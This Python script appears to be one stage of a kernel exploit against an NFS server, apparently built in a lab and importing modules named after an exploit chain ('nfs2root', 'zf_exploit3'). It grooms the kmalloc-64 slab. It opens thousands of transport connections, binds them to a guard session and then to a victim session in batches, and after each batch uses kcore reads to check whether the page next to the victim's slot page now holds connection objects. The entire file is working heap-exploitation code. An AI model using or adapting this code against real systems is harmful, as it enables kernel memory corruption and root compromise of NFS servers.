#!/usr/bin/env python3
"""prebind3_probe: massive post-X kmalloc-64 drain.  fill96 -> guard ->
connect N transports and BIND them to the guard (before X) -> victim through
new_slot_session (single slot page) -> bind the transports to the victim in
batches, checking with kcore after every batch whether X+1 became a kmalloc-64
page.  Root + TF_KC=1.  Env: P3_N, P3_BATCH, P3_FILL.
"""
import os
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
N = int(os.environ.get("P3_N", "2000"))
BATCH = int(os.environ.get("P3_BATCH", "64"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402
import tf2_chain as TC     # noqa: E402

K = T.KCX
CACHED, SLOTS = 100, 42


def pinfo(pg):
    p = K.page(pg) or {}
    try:
        mem = K.read(pg, 0x1000)
    except Exception:                                    # noqa: BLE001
        mem = b""
    nconn = sum(1 for o in range(0, len(mem) - 0x40 + 1, 0x40)
                if C2.is_conn(mem, o) is not None)
    return p, nconn, sum(1 for b in mem if b)


def bind(cx, sid):
    st, body, _f = cx.call(Z.compound(b"", [Z.p32(Z.OP_BIND_CONN) + sid
                                           + Z.p32(1) + Z.p32(0)]),
                           label="bind")
    ops = Z.walk(body)[1]
    return bool(st == Z.E_OK and ops and not ops[0][1])


def main():
    ch = T._new_chain()
    ch.fill96(n=int(os.environ.get("P3_FILL", "96")), why="p3")
    guard, _c, _r = ch.cn.create_session(CACHED, SLOTS, "guard")
    print("[p3] guard, connecting %d" % N, flush=True)
    pre = T._s1_pre_conns(ch, N)
    print("[p3] connected %d, warming to guard" % len(pre), flush=True)
    warm = 0
    for c in pre:
        if bind(c, guard):
            warm += 1
    print("[p3] warmed %d/%d free64=%s" %
          (warm, len(pre),
           (TC.slabinfo().get("kmalloc-64") or {}).get("free")), flush=True)
    sid, cached, reqs = ch.new_slot_session(CACHED, SLOTS, "victim")
    s = K.sess(sid)
    if not s:
        print("[p3] victim session not found", flush=True)
        return 1
    slots = [K.q(s + 176 + 8 * i) for i in range(SLOTS)]
    X = slots[0] & ~0xFFF
    print("[p3] X=%#x pages=%d free64=%s" %
          (X, len({a & ~0xFFF for a in slots}),
           (TC.slabinfo().get("kmalloc-64") or {}).get("free")), flush=True)
    made = 0
    hit = None
    for i, c in enumerate(pre):
        if bind(c, sid):
            made += 1
            ch.socks.append(c)
        else:
            c.close()
        if (i + 1) % BATCH == 0 or i + 1 == len(pre):
            p1, nc, nz = pinfo(X + 0x1000)
            print("[p3] binds=%d free64=%s X+1=%r conns=%d nz=%d" %
                  (i + 1, (TC.slabinfo().get("kmalloc-64") or {}).get("free"),
                   p1, nc, nz), flush=True)
            if p1.get("objects") == 64 and nc > 0:
                hit = i + 1
                break
    print("[p3] HIT at %s / made=%d" % (hit, made), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
